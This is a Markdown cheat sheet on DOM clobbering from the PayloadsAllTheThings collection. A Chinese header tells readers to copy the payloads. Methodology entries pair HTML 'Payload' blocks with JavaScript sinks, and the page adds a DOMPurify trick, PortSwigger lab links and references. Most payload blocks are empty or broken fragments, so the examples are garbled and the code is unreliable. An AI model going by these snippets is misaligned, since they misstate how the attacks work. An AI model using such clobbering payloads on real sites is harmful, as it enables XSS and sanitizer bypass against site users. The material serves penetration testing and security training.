# DOM Clobbering（DOM Clobbering）

> 来源：PayloadsAllTheThings · MIT · 路径 `DOM Clobbering/`
> 用法：先看「入口/触发」→ 抄载荷 → 用「验证」一节的判据确认，别把「载荷能发出去」当成漏洞成立。
> DOM Clobbering is a technique where global variables can be overwritten or "clobbered" by naming HTML elements with certain IDs or names. This can cause unexpected behavior in scripts and potentially lead to security vulnerabilities.

## Tools

- [SoheilKhodayari/DOMClobbering](https://domclob.xyz/domc_markups/list) - Comprehensive List of DOM Clobbering Payloads for Mobile and Desktop Web Browsers
- [yeswehack/Dom-Explorer](https://github.com/yeswehack/Dom-Explorer) - A web-based tool designed for testing various HTML parsers and sanitizers.
- [yeswehack/Dom-Explorer Live](https://yeswehack.github.io/Dom-Explorer/dom-explorer#eyJpbnB1dCI6IiIsInBpcGVsaW5lcyI6W3siaWQiOiJ0ZGpvZjYwNSIsIm5hbWUiOiJEb20gVHJlZSIsInBpcGVzIjpbeyJuYW1lIjoiRG9tUGFyc2VyIiwiaWQiOiJhYjU1anN2YyIsImhpZGUiOmZhbHNlLCJza2lwIjpmYWxzZSwib3B0cyI6eyJ0eXBlIjoidGV4dC9odG1sIiwic2VsZWN0b3IiOiJib2R5Iiwib3V0cHV0IjoiaW5uZXJIVE1MIiwiYWRkRG9jdHlwZSI6dHJ1ZX19XX1dfQ==) - Reveal how browsers parse HTML and find mutated XSS vulnerabilities

## Methodology

Exploitation requires any kind of `HTML injection` in the page.

- Clobbering `x.y.value`

    ```html
    // Payload
    I've been clobbered

    // Sink
    alert(x.y.value);
    ```

- Clobbering `x.y` using ID and name attributes together to form a DOM collection

    ```html
    // Payload
    

    // Sink
    alert(x.y)
    ```

- Clobbering `x.y.z` - 3 levels deep

    ```html
    // Payload
    
    

    // Sink
    alert(x.y.z)
    ```

- Clobbering `a.b.c.d` - more than 3 levels

    ```html
    // Payload
    test' name=b>">
    @import '//portswigger.net';

    // Sink
    alert(a.b.c.d)
    ```

- Clobbering `forEach` (Chrome only)

    ```html
    // Payload
    
    
    
    

    // Sink
    x.y.forEach(element=>alert(element))
    ```

- Clobbering `document.getElementById()` using `` or `` tag with the same `id` attribute

    ```html
    // Payloads
    clobbered
    clobbered


    // Sink
    
    alert(document.getElementById('cdnDomain').innerText);//clobbbered
    
    ```

- Clobbering `x.username`

    ```html
    // Payload
    

    // Sink
    
    alert(x.username)//Clobbered-username
    alert(x.password)//Clobbered-password
    
    ```

- Clobbering (Firefox only)

    ```html
    // Payload
    ">

    // Sink
    
    alert(x)//Firefox<>
    
    ```

- Clobbering (Chrome only)

    ```html
    // Payload
    ">

    // Sink
    
    alert(x.xyz)//a://Clobbered<>
    
    ```

## Tricks

- DomPurify allows the protocol `cid:`, which doesn't encode double quote (`"`): ``

## Labs

- [PortSwigger - Exploiting DOM clobbering to enable XSS](https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-xss-exploiting-dom-clobbering)
- [PortSwigger - Clobbering DOM attributes to bypass HTML filters](https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-clobbering-attributes-to-bypass-html-filters)
- [PortSwigger - DOM clobbering test case protected by CSP](https://portswigger-labs.net/dom-invader/testcases/augmented-dom-script-dom-clobbering-csp/)

## References

- [Bypassing CSP via DOM clobbering - Gareth Heyes - June 5, 2023](https://web.archive.org/web/20251114182213/https://portswigger.net/research/bypassing-csp-via-dom-clobbering)
- [DOM Clobbering - HackTricks - January 27, 2023](https://web.archive.org/web/20241215205040/https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting/dom-clobbering)
- [DOM Clobbering - PortSwigger - September 25, 2020](https://web.archive.org/web/20260218083100/https://portswigger.net/web-security/dom-based/dom-clobbering)
- [DOM Clobbering strikes back - Gareth Heyes - February 6, 2020](https://web.archive.org/web/20200224065316/https://portswigger.net/research/dom-clobbering-strikes-back)
- [Hijacking service workers via DOM Clobbering - Gareth Heyes - November 29, 2022](https://web.archive.org/web/20260123013910/https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering)